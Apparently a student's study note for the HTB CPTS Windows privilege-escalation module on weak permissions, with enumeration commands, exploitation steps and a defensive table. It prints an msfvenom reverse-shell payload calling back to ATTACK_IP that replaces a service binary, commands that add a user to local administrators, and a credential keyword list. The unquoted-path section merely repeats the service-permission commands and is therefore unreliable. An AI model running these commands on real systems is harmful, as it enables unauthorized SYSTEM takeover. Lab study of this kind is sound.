---
tags:
  - cpts
  - penetration-testing
  - weak-permissions-privilege-escalation
date: "2023-10-15"
status: complete
difficulty: intermediate

# Weak Permissions Privilege Escalation

> **🎯 Objective:** Exploit weak permissions to escalate privileges on a target system.

---

## 📋 Overview

Weak permissions are common in third-party software and custom applications. Services typically run with SYSTEM privileges, making permission flaws a direct path to complete system control. Key vectors include file system ACLs, service permissions, unquoted paths, registry ACLs, and autorun binaries.

**Key Concepts:**
- File System ACLs
- Service Permissions
- Unquoted Paths
- Registry ACLs
- Autorun Binaries

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
.\SharpUp.exe audit
accesschk.exe /accepteula -quvcw [SERVICE_NAME]
```

### Service-Specific Enumeration
```bash
icacls "C:\Program Files (x86)\PCProtect\SecurityService.exe"
sc config WindscribeService binpath="cmd /c net localgroup administrators htb-student /add"
wmic service get name,displayname,pathname,startmode |findstr /i "auto" | findstr /i /v "c:\windows\\\" | findstr /i /v """
reg query HKLM\System\CurrentControlSet\Services\[SERVICE] /s
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `SecurityService.exe` | Vulnerable service binary with weak permissions |
| `WindscribeService.exe` | Service with modifiable path and permissions |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Permissive File System ACLs | Full control over service binaries | High |
| Weak Service Permissions | Unauthorized access to modify service paths and permissions | Medium-High |
| Unquoted Service Paths | Execution of arbitrary commands via unquoted paths | Medium |
| Permissive Registry ACLs | Modification of registry keys for privilege escalation | High |

### Misconfiguration Checklist
- [ ] Permissive File System ACLs
- [ ] Weak Service Permissions
- [ ] Unquoted Service Paths
- [ ] Permissive Registry ACLs

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Permissive File System ACLs
```bash
# Backup original binary
copy "C:\Program Files (x86)\PCProtect\SecurityService.exe" SecurityService.exe.bak

# Generate malicious binary
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACK_IP LPORT=4444 -f exe > malicious.exe

# Replace service binary
copy /Y malicious.exe "C:\Program Files (x86)\PCProtect\SecurityService.exe"

# Start service for SYSTEM shell
sc start SecurityService
```

### Attack Vector 2: Weak Service Permissions
```bash
# Modify service binary path
sc config WindscribeService binpath="cmd /c net localgroup administrators htb-student /add"

# Stop and start service to execute command
sc stop WindscribeService
sc start WindscribeService

# Verify privilege escalation
net localgroup administrators
```

### Attack Vector 3: Unquoted Service Paths
```bash
# Check current local admin group
net localgroup administrators

# Modify service binary path
sc config WindscribeService binpath="cmd /c net localgroup administrators htb-student /add"

# Stop and start service to execute command
sc stop WindscribeService
sc start WindscribeService

# Verify privilege escalation
net localgroup administrators
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Access flag as administrator
type C:\Users\Administrator\Desktop\WeakPerms\flag.txt
```

### Persistence & Lateral Movement
```bash
# Restore original binary path
sc config WindscribeService binpath="C:\Program Files (x86)\Windscribe\WindscribeService.exe"

# Start service normally
sc start WindscribeService
```

---

## 🗺️ Exam Mental Model

```text
Weak Permissions -> File System ACLs -> Binary Replacement Attack
                    Service Permissions -> Path Modification Attack
                    Unquoted Paths -> Execution Order Analysis
                    Registry ACLs -> Registry Modification Attack
                    Autorun Binaries -> Autorun Exploitation
```

> [!SUCCESS] Weak Permissions Rule of Thumb
> Always check for permissive permissions on service binaries and registry keys.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Permissive File System ACLs | Monitor file system changes (Event ID 5624) | Implement least privilege for service accounts |
| Weak Service Permissions | Monitor service configuration changes (Event ID 7040) | Regular permission audits on critical binaries |
| Unquoted Service Paths | Monitor process creation events (Event ID 4688) | Restrict write access to system directories |
| Permissive Registry ACLs | Monitor registry modifications (Event ID 4657) | Use Application Control policies |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Third-party software commonly has weak permissions.
> 2. Service binaries are high-value targets due to SYSTEM privileges.
> 3. Multiple attack vectors exist (files, services, registry, autorun).
> 4. AccessChk and SharpUp are essential enumeration tools.
> 5. Cleanup is important to avoid detection and maintain operations.

---

## 🔗 Related Topics

- [[Service Permissions]]
- [[File System ACLs]]
- [[Registry ACLs]]
- [[Unquoted Service Paths]]

---

## 🧪 Practice

- [ ] HTB Room: WeakPerms
- [ ] CTF Challenge: Privilege Escalation via Weak Permissions
- [ ] Reproduce exploit manually without tools